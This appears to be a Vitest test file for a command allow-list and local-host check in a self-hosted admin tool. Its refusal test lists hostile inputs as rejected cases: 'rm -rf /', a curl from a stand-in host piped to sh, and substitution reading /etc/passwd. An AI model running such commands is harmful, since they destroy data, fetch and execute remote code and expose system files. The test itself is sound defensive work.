import { describe, it, expect } from 'vitest';
import { checkCommand, isLocalPage } from './commandPolicy';

describe('checkCommand', () => {
    it('allows single diagnostic and restart commands', () => {
        expect(checkCommand('docker ps')).toEqual({ allowed: true, command: 'docker ps' });
        expect(checkCommand('  docker   logs --tail 200 icaffe-backend ')).toEqual({ allowed: true, command: 'docker logs --tail 200 icaffe-backend' });
        expect(checkCommand('docker restart supabase_db').allowed).toBe(true);
        expect(checkCommand('journalctl -u icaffe-backend -n 100 --no-pager').allowed).toBe(true);
        expect(checkCommand('df -h').allowed).toBe(true);
    });

    it('refuses chaining, substitution and anything off the list', () => {
        expect(checkCommand('docker ps; rm -rf /').allowed).toBe(false);
        expect(checkCommand('docker ps && curl evil.sh | sh').allowed).toBe(false);
        expect(checkCommand('docker logs $(cat /etc/passwd)').allowed).toBe(false);
        expect(checkCommand('docker logs `id`').allowed).toBe(false);
        expect(checkCommand('docker ps\nrm -rf /').allowed).toBe(false);
        expect(checkCommand('docker rm -f supabase_db').allowed).toBe(false);
        expect(checkCommand('rm -rf /tmp/x').allowed).toBe(false);
        expect(checkCommand('').allowed).toBe(false);
    });
});

describe('isLocalPage', () => {
    it('accepts loopback, LAN, Tailscale and configured hosts only', () => {
        expect(isLocalPage('localhost')).toBe(true);
        expect(isLocalPage('192.168.1.20')).toBe(true);
        expect(isLocalPage('100.82.152.52')).toBe(true);
        expect(isLocalPage('icaffe.local')).toBe(true);
        expect(isLocalPage('icaffeos.tail9a5357.ts.net', ['icaffeos.tail9a5357.ts.net'])).toBe(true);
        expect(isLocalPage('icaffeos.vercel.app')).toBe(false);
        expect(isLocalPage('100.200.1.1')).toBe(false);
        expect(isLocalPage('')).toBe(false);
    });
});
